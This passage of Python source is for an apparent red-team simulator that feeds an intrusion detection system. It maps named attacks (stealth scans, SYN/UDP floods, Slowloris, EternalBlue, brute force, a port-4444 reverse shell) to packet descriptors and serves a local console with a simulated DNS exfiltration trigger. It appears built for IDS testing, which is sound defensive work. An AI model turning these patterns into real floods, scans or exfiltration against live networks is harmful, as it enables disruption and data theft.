            return [{"proto": "TCP", "src_ip": src_ip, "dst_ip": target, "dst_port": 80 + i, "flags": "FPU"} for i in range(4)]
        if "NULL" in k:
            return [{"proto": "TCP", "src_ip": src_ip, "dst_ip": target, "dst_port": 440 + i, "flags": ""} for i in range(4)]
        if "FIN" in k:
            return [{"proto": "TCP", "src_ip": src_ip, "dst_ip": target, "dst_port": 20 + i, "flags": "F"} for i in range(4)]
        if "ACK" in k:
            return [{"proto": "TCP", "src_ip": src_ip, "dst_ip": target, "dst_port": 100 + i, "flags": "A"} for i in range(16)]
        if "UDP" in k:
            return [{"proto": "UDP", "src_ip": src_ip, "dst_ip": target, "dst_port": 1000 + i} for i in range(16)]
        if "PING" in k:
            return [{"proto": "ICMP", "src_ip": src_ip, "dst_ip": target} for _ in range(11)]
        if "ETERNALBLUE" in k or "SMB" in k:
            return [{"proto": "TCP", "src_ip": src_ip, "dst_ip": target, "dst_port": 445, "flags": "S"}]
        if any(x in k for x in ("SYN_STEALTH", "TCP_CONNECT", "FAST_PORT", "FULL_PORT", "AGGRESSIVE")):
            ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 1433, 3306, 3389, 5432, 6379, 8080]
            return [{"proto": "TCP", "src_ip": src_ip, "dst_ip": target, "dst_port": p, "flags": "S"} for p in ports]
        return [{
            "proto": "DIRECT_EVENT",
            "src_ip": src_ip,
            "dst_port": profile.get("default_ports", [80])[0] if profile.get("default_ports") else 80,
            "attack_type": profile.get("name", key),
            "severity": profile.get("severity", "HIGH"),
            "details": {
                "mitre": profile.get("mitre_attack_id", "T1046"),
                "nmapArgs": profile.get("nmap_args", []),
                "target": target,
                "technique": profile.get("description", ""),
                "liveScan": self.nmap_installed,
            },
        }]

    def _build_vector_descriptors(self, key: str, vec: dict, src_ip: str, target: str, port):
        k = key.upper()
        if "MAC_SPOOF" in k or "ARP" in k:
            return [
                {"proto": "TCP", "src_ip": src_ip, "dst_ip": target, "dst_port": 80, "flags": "S", "mac": "00:50:56:c0:00:08"},
                {"proto": "TCP", "src_ip": src_ip, "dst_ip": target, "dst_port": 80, "flags": "S", "mac": "de:ad:be:ef:13:37"},
            ]
        if "SYN_FLOOD" in k:
            return [{"proto": "TCP", "src_ip": src_ip, "dst_ip": target, "dst_port": int(port or 80), "flags": "S", "src_port": 40000 + i} for i in range(52)]
        if "HTTP" in k or "SLOWLORIS" in k:
            return [{"proto": "TCP", "src_ip": src_ip, "dst_ip": target, "dst_port": 80, "flags": "S", "src_port": 41000 + i} for i in range(22)]
        if "UDP_FLOOD" in k:
            return [{"proto": "UDP", "src_ip": src_ip, "dst_ip": target, "dst_port": int(port or 53), "src_port": 42000 + i} for i in range(32)]
        if "ICMP" in k:
            return [{"proto": "ICMP", "src_ip": src_ip, "dst_ip": target} for _ in range(12)]
        if "BRUTE" in k or "RDP" in k or "REDIS" in k:
            return [{"proto": "TCP", "src_ip": src_ip, "dst_ip": target, "dst_port": int(port or 22), "flags": "S", "src_port": 43000 + i} for i in range(6)]
        if "REVERSE_SHELL" in k:
            return [{"proto": "TCP", "src_ip": src_ip, "dst_port": 4444, "dst_ip": target, "flags": "S"}]
        return [{
            "proto": "DIRECT_EVENT",
            "src_ip": src_ip,
            "dst_port": int(port or 80),
            "attack_type": vec.get("name", key),
            "severity": vec.get("severity", "HIGH"),
            "details": {
                "category": vec.get("category", "General"),
                "mitre": vec.get("mitre_attack_id", "T1498"),
                "description": vec.get("description", ""),
                "target": target,
            },
        }]

    def _dispatch_alert_to_backend(self, backend: str, source_ip: str, target_port, attack_type: str, severity: str, details: dict):
        payload = {
            "sourceIp": source_ip,
            "targetPort": target_port,
            "attackType": attack_type,
            "severity": severity,
            "timestamp": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
            "details": details,
        }
        try:
            req_data = json.dumps(payload).encode("utf-8")
            req = urllib.request.Request(
                f"{backend}/api/alerts",
                data=req_data,
                headers={"Content-Type": "application/json", "User-Agent": "AegisRedTeamGUI"},
            )
            with urllib.request.urlopen(req, timeout=3) as resp:
                if resp.status in (200, 201):
                    self.backend_online = True
                    res_body = json.loads(resp.read().decode("utf-8"))
                    alert_info = res_body.get("alert", {})
                    mitig_len = len(alert_info.get("mitigationScript", ""))
                    self._log(
                        f"    [IDS INGESTION OK] Alert ID: {alert_info.get('_id', 'local')} | Playbook Attached: {mitig_len} bytes",
                        "SUCCESS",
                    )
                else:
                    self._log(f"    [IDS INGESTION HTTP {resp.status}]", "WARN")
        except urllib.error.URLError:
            self.backend_online = False
            self._log(f"    [!] Backend not reachable at {backend}. (Alert recorded locally)", "WARN")
        except Exception as e:
            self._log(f"    [-] Alert dispatch error: {e}", "ERROR")


# ─────────────────────────────────────────────────────────────────────────────
# Embedded Local Web Server for HD Desktop Console
# ─────────────────────────────────────────────────────────────────────────────
class ThreadingHTTPServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = (sys.platform != "win32")


def create_http_server(engine: RedTeamEngine, shutdown_event: threading.Event, port: int = 0):
    """Create the local loopback HTTP server powering console_ui.html."""

    class ConsoleHandler(http.server.BaseHTTPRequestHandler):
        def log_message(self, format, *args):
            # Suppress noisy stdout access logs per poll request
            return

        def _send_json(self, data: dict, status: int = 200):
            body = json.dumps(data).encode("utf-8")
            self.send_response(status)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Cache-Control", "no-store")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def _read_json(self) -> dict:
            length = int(self.headers.get("Content-Length", "0") or 0)
            if length <= 0:
                return {}
            raw = self.rfile.read(length).decode("utf-8")
            return json.loads(raw) if raw else {}

        def do_GET(self):
            parsed = urllib.parse.urlparse(self.path)
            if parsed.path in ("/", "/index.html"):
                if not os.path.isfile(UI_HTML_PATH):
                    self._send_json({"error": "console_ui.html missing"}, 500)
                    return
                with open(UI_HTML_PATH, "rb") as f:
                    html_bytes = f.read()
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Cache-Control", "no-store")
                self.send_header("Content-Length", str(len(html_bytes)))
                self.end_headers()
                self.wfile.write(html_bytes)
                return

            if parsed.path in ("/redteam-icon.svg", "/redteam-icon.png", "/favicon.ico"):
                asset_map = {
                    "/redteam-icon.svg": (REDTEAM_SVG_PATH, "image/svg+xml"),
                    "/redteam-icon.png": (REDTEAM_PNG_PATH, "image/png"),
                    "/favicon.ico": (REDTEAM_ICO_PATH, "image/x-icon"),
                }
                fpath, mime = asset_map[parsed.path]
                if not os.path.isfile(fpath):
                    self._send_json({"error": "icon asset missing"}, 404)
                    return
                with open(fpath, "rb") as f:
                    data = f.read()
                self.send_response(200)
                self.send_header("Content-Type", mime)
                self.send_header("Cache-Control", "no-store")
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)
                return

            if parsed.path == "/api/state":
                self._send_json({"state": engine.get_full_state(), "logs": engine.get_logs(0)})
                return

            if parsed.path == "/api/poll":
                qs = urllib.parse.parse_qs(parsed.query)
                since = int((qs.get("since") or ["0"])[0])
                self._send_json({
                    "logs": engine.get_logs(since),
                    "status": engine.get_status_snapshot(),
                })
                return

            self._send_json({"error": "Not found"}, 404)

        def do_POST(self):
            parsed = urllib.parse.urlparse(self.path)
            try:
                body = self._read_json()
            except Exception:
                body = {}

            if parsed.path == "/api/settings":
                engine.update_settings(body)
                self._send_json({"ok": True, "state": engine.get_full_state()})
                return

            if parsed.path == "/api/scan":
                ok, msg = engine.execute_scan(body.get("key", ""), int(body.get("burst", 1)))
                self._send_json({"ok": ok, "message": msg}, 200 if ok else 400)
                return

            if parsed.path == "/api/scan/all":
                engine.run_all_scans()
                self._send_json({"ok": True})
                return

            if parsed.path == "/api/preset":
                ok, msg = engine.run_preset_scenario(body.get("id", ""))
                self._send_json({"ok": ok, "message": msg}, 200 if ok else 400)
                return

            if parsed.path == "/api/vector":
                ok, msg = engine.execute_vector(body.get("key", ""), int(body.get("burst", 1)))
                self._send_json({"ok": ok, "message": msg}, 200 if ok else 400)
                return

            if parsed.path == "/api/dns/exfil":
                ptype = body.get("mode", "Credit Card Numbers (1000 PANs)")
                count = int(body.get("count", 1))
                engine.fire_dns_exfil(ptype, count)
                self._send_json({"ok": True})
                return

            if parsed.path == "/api/dns/benign":
                engine.fire_benign_dns_query()
                self._send_json({"ok": True})
                return

            if parsed.path == "/api/stop":
                engine.stop_all_tasks()
                self._send_json({"ok": True})
                return

            if parsed.path == "/api/logs/clear":
                engine.clear_logs()
                self._send_json({"ok": True})
                return

            if parsed.path == "/api/check-nmap":
                engine.recheck_nmap()
                self._send_json({"ok": True, "state": engine.get_full_state()})
                return

            if parsed.path == "/api/test-backend":
                engine.test_backend_health()
                self._send_json({"ok": True, "state": engine.get_full_state()})
                return

            if parsed.path == "/api/reload-rules":
                engine.reload_rules()
                self._send_json({"ok": True, "state": engine.get_full_state()})
                return

            if parsed.path == "/api/shutdown":
                self._send_json({"ok": True})
                shutdown_event.set()
                return

            self._send_json({"error": "Not found"}, 404)

    return ThreadingHTTPServer(("127.0.0.1", port), ConsoleHandler)


# ─────────────────────────────────────────────────────────────────────────────
# Per-Monitor DPI-Aware Tkinter Fallback Launcher (only if --classic-tk used)
# ─────────────────────────────────────────────────────────────────────────────
def run_dpi_aware_tk_fallback(engine: RedTeamEngine, url: str):
    enable_windows_dpi_awareness()
    import tkinter as tk
    from tkinter import scrolledtext

    root = tk.Tk()
    root.title("AEGIS // RED TEAM CONSOLE (DPI-Aware Fallback)")
    root.geometry("1080x740")
    root.configure(bg="#09090b")
    if os.path.isfile(REDTEAM_ICO_PATH):
        try:
            root.iconbitmap(REDTEAM_ICO_PATH)
        except Exception:
            pass

    hdr = tk.Frame(root, bg="#09090b", padx=14, pady=10, highlightbackground="#27272a", highlightthickness=1)
    hdr.pack(fill="x")
    tk.Label(
        hdr,
        text="AEGIS // RED TEAM CONSOLE",
        bg="#09090b",
        fg="#f4f4f5",
        font=("Consolas", 12, "bold"),
    ).pack(side="left")
    tk.Button(
        hdr,
        text="OPEN WEB CONSOLE",
        command=lambda: webbrowser.open(url),
        bg="#18181b",
        fg="#67e8f9",
        font=("Consolas", 9, "bold"),
        relief="flat",
        padx=12,
        pady=4,
    ).pack(side="right")
    tk.Button(
        hdr,
        text="RUN ALL SCANS",
        command=engine.run_all_scans,
        bg="#450a0a",
        fg="#f87171",
        font=("Consolas", 9, "bold"),
        relief="flat",
        padx=12,
        pady=4,
    ).pack(side="right", padx=6)

    log_box = scrolledtext.ScrolledText(
        root, bg="#09090b", fg="#d4d4d8", font=("Consolas", 10), relief="flat", state="disabled"
    )
    log_box.pack(fill="both", expand=True, padx=12, pady=12)

    seen_id = [0]

    def on_tk_close():
        from tkinter import messagebox
        if messagebox.askyesno("Confirm Exit", "Are you sure you want to exit AEGIS // RED TEAM CONSOLE?"):
            root.destroy()

    root.protocol("WM_DELETE_WINDOW", on_tk_close)

    def pump():
        entries = engine.get_logs(seen_id[0])
        if entries:
            log_box.configure(state="normal")
            for e in entries:
                seen_id[0] = max(seen_id[0], e["id"])
                log_box.insert("end", f"[{e['ts']}] {e['msg']}\n")
            log_box.see("end")
            log_box.configure(state="disabled")
        root.after(250, pump)

    pump()
    root.mainloop()


# ─────────────────────────────────────────────────────────────────────────────
# Desktop Window Entrypoint
# ─────────────────────────────────────────────────────────────────────────────
_RETAINED_ICONS = []


def set_process_app_user_model_id(app_id: str):
    """Assign a unique Windows AppUserModelID so Taskbar separates GUI from python.exe."""
    if sys.platform != "win32":
        return
    try:
        ctypes.windll.shell32.SetCurrentProcessExplicitAppUserModelID(app_id)
    except Exception:
        pass


def apply_win32_window_icon_async(ico_path: str, title_match: str, win_ref=None):
    """Apply pixel-matched HiDPI .ico (class + window icons + dark titlebar) on Windows."""
    if sys.platform != "win32" or not os.path.isfile(ico_path):
        return

    enable_windows_dpi_awareness()

    def worker():
        u32 = ctypes.windll.user32
        u32.LoadImageW.restype = ctypes.c_void_p
        u32.LoadImageW.argtypes = [ctypes.c_void_p, ctypes.c_wchar_p, ctypes.c_uint, ctypes.c_int, ctypes.c_int, ctypes.c_uint]
        u32.SendMessageW.restype = ctypes.c_ssize_t
        u32.SendMessageW.argtypes = [ctypes.c_void_p, ctypes.c_uint, ctypes.c_size_t, ctypes.c_void_p]
        u32.SetClassLongPtrW.restype = ctypes.c_void_p
        u32.SetClassLongPtrW.argtypes = [ctypes.c_void_p, ctypes.c_int, ctypes.c_void_p]
        u32.IsWindowVisible.argtypes = [ctypes.c_void_p]
        u32.GetWindowTextW.argtypes = [ctypes.c_void_p, ctypes.c_wchar_p, ctypes.c_int]

        WM_SETICON = 0x0080
        ICON_SMALL, ICON_BIG = 0, 1
        GCLP_HICON, GCLP_HICONSM = -14, -34
        IMAGE_ICON, LR_LOADFROMFILE = 1, 0x0010

        sm_px = max(16, u32.GetSystemMetrics(49))  # SM_CXSMICON (24 at 150% DPI)
        lg_px = max(32, u32.GetSystemMetrics(11))  # SM_CXICON (48 at 150% DPI)

        h_sm = u32.LoadImageW(None, ico_path, IMAGE_ICON, sm_px, sm_px, LR_LOADFROMFILE)
        h_lg = u32.LoadImageW(None, ico_path, IMAGE_ICON, lg_px, lg_px, LR_LOADFROMFILE)
        if not h_sm and not h_lg:
            return
        _RETAINED_ICONS.extend([h for h in (h_sm, h_lg) if h])

        def stamp_hwnd(hwnd: int):
            if h_sm:
                u32.SetClassLongPtrW(hwnd, GCLP_HICONSM, h_sm)
                u32.SendMessageW(hwnd, WM_SETICON, ICON_SMALL, h_sm)
            if h_lg:
                u32.SetClassLongPtrW(hwnd, GCLP_HICON, h_lg)
                u32.SendMessageW(hwnd, WM_SETICON, ICON_BIG, h_lg)
            try:
                ctypes.windll.dwmapi.DwmSetWindowAttribute(
                    ctypes.c_void_p(hwnd), 20, ctypes.byref(ctypes.c_int(1)), 4
                )
            except Exception:
                pass

        if win_ref is not None:
            for _ in range(30):
                try:
                    native = getattr(win_ref, "native", None)
                    if native is not None:
                        hwnd = int(native.Handle.ToInt64())
                        if hwnd:
                            stamp_hwnd(hwnd)
                            return
                except Exception:
                    pass
                time.sleep(0.15)

        WNDENUMPROC = ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p)
        hits = 0

        def enum_cb(hwnd, _lp):
            nonlocal hits
            if not u32.IsWindowVisible(hwnd):
                return True
            buf = ctypes.create_unicode_buffer(512)
            u32.GetWindowTextW(hwnd, buf, 512)
            if title_match.lower() in buf.value.lower():
                stamp_hwnd(hwnd)
                hits += 1
            return True

        cb = WNDENUMPROC(enum_cb)
        for _ in range(25):
            u32.EnumWindows(cb, 0)
            if hits >= 5:
                break
            time.sleep(0.4)

    threading.Thread(target=worker, daemon=True).start()


def confirm_exit_dialog(title: str, message: str) -> bool:
    """Show a native 'Are you sure you want to exit?' confirmation dialog."""
    if sys.platform == "win32":
        enable_windows_dpi_awareness()
        u32 = ctypes.windll.user32
        u32.MessageBoxW.restype = ctypes.c_int
        u32.MessageBoxW.argtypes = [ctypes.c_void_p, ctypes.c_wchar_p, ctypes.c_wchar_p, ctypes.c_uint]
        # MB_YESNO (0x4) | MB_ICONQUESTION (0x20) | MB_DEFBUTTON2 (0x100) | MB_SETFOREGROUND (0x10000) | MB_TOPMOST (0x40000)
        flags = 0x00000004 | 0x00000020 | 0x00000100 | 0x00010000 | 0x00040000
        return u32.MessageBoxW(None, message, title, flags) == 6  # IDYES == 6
    try:
        import tkinter as tk
        from tkinter import messagebox
        r = tk.Tk()
        r.withdraw()
        ans = messagebox.askyesno(title, message)
        r.destroy()
        return ans
    except Exception:
        return True


def run_pywebview_console(
    url: str,
    title: str,
    ico_path: str,
    width: int,
    height: int,
    shutdown_event: threading.Event,
    confirm_exit: bool = True,
) -> bool:
    """Host the UI inside a native Edge WebView2 desktop window with in-app exit modal."""
    try:
        webview = importlib.import_module("webview")
    except Exception:
        return False

    set_process_app_user_model_id("AegisCampus.IDS.RedTeamConsole")
    enable_windows_dpi_awareness()

    win_holder = [None]
    confirmed = [not confirm_exit]

    class DesktopApi:
        def confirm_exit(self):
            confirmed[0] = True
            if win_holder[0] is not None:
                try:
                    win_holder[0].destroy()
                except Exception:
                    pass

    api = DesktopApi()
    win = webview.create_window(
        title,
        url=url,
        js_api=api,
        width=width,
        height=height,
        min_size=(540, 480),
        background_color="#09090b",
        text_select=True,
    )
    win_holder[0] = win

    def on_closing():
        if confirmed[0] or shutdown_event.is_set():
            return True
        # Trigger the styled in-app exit modal while keeping the window visible
        threading.Thread(
            target=lambda: win.evaluate_js("window.__aegisRequestExit && window.__aegisRequestExit()"),
            daemon=True,
        ).start()
        return False

    def on_started():
        apply_win32_window_icon_async(ico_path, title, win_ref=win)
        if shutdown_event.is_set():
            try:
                win.destroy()
            except Exception:
                pass

    def on_shown():
        apply_win32_window_icon_async(ico_path, title, win_ref=win)

    win.events.closing += on_closing
    win.events.shown += on_shown
    webview.start(
        on_started,
        gui="edgechromium",
        icon=ico_path if os.path.isfile(ico_path) else None,
    )
    return True


DEFAULT_UI_PORT = 3002


def main():
    parser = argparse.ArgumentParser(description="AegisCampus IDS Red Team Simulator")
    parser.add_argument("--two-system", action="store_true", help="Disable default Single-PC Edge Agent routing")
    parser.add_argument("--classic-tk", action="store_true", help="Force Per-Monitor DPI-Aware Tkinter fallback UI")
    parser.add_argument("--no-confirm-exit", action="store_true", help="Close immediately without exit confirmation prompt")
    parser.add_argument("--stop-on-close", action="store_true", help="Stop local Red Team web server when desktop GUI closes")
    parser.add_argument("--port", type=int, default=DEFAULT_UI_PORT, help=f"Local UI HTTP port (default: {DEFAULT_UI_PORT}, 0 = ephemeral)")
    args, _unknown = parser.parse_known_args()

    engine = RedTeamEngine(single_system_default=not args.two_system)
    shutdown_event = threading.Event()
    try:
        server = create_http_server(engine, shutdown_event, port=args.port)
    except OSError:
        if args.port == 0:
            raise
        server = create_http_server(engine, shutdown_event, port=0)
    actual_port = server.server_address[1]
    url = f"http://127.0.0.1:{actual_port}/"

    server_thread = threading.Thread(target=server.serve_forever, daemon=True)
    server_thread.start()

    print(f"[*] AegisCampus Red Team Console running at {url}")

    if args.classic_tk:
        try:
            run_dpi_aware_tk_fallback(engine, url)
        finally:
            server.shutdown()
            server.server_close()
        return

    tmp_profile = None
    proc = None
    try:
        hosted = run_pywebview_console(
            url=url,
            title="AEGIS // RED TEAM CONSOLE",
            ico_path=REDTEAM_ICO_PATH,
            width=1180,
            height=760,
            shutdown_event=shutdown_event,
            confirm_exit=not args.no_confirm_exit,
        )
        if not hosted:
            browser_exe = find_chromium_app_browser()
            if browser_exe:
                tmp_profile = tempfile.mkdtemp(prefix="aegis_redteam_ui_")
                cmd = [
                    browser_exe,
                    f"--app={url}",
                    "--window-size=1180,760",
                    "--class=AegisRedTeamConsole",
                    f"--user-data-dir={tmp_profile}",
                    "--no-first-run",
                    "--no-default-browser-check",
                    "--disable-extensions",
                ]
                while not shutdown_event.is_set():
                    proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                    apply_win32_window_icon_async(REDTEAM_ICO_PATH, "AEGIS // RED TEAM CONSOLE")
                    while proc.poll() is None and not shutdown_event.is_set():
                        time.sleep(0.25)
                    if shutdown_event.is_set():
                        if proc.poll() is None:
                            proc.terminate()
                        break
                    if args.no_confirm_exit or confirm_exit_dialog(
                        "Confirm Exit — AEGIS // RED TEAM CONSOLE",
                        "Are you sure you want to close the desktop window? (Web console stays active in browser)",
                    ):
                        break
            else:
                print("[!] Edge/Chrome binary not found; opening default browser & keeping local console alive...")
                webbrowser.open(url)
                while not shutdown_event.is_set():
                    time.sleep(0.3)

        if not args.stop_on_close and not shutdown_event.is_set():
            print(f"[*] GUI window closed. Red Team Web Console stays active at {url} — press Ctrl+C to stop server.")
            while not shutdown_event.is_set():
                time.sleep(0.3)
    except KeyboardInterrupt:
        pass
    finally:
        if proc is not None and proc.poll() is None:
            proc.terminate()
        engine.stop_all_tasks()
        server.shutdown()
        server.server_close()
        if tmp_profile:
            shutil.rmtree(tmp_profile, ignore_errors=True)


if __name__ == "__main__":
    main()
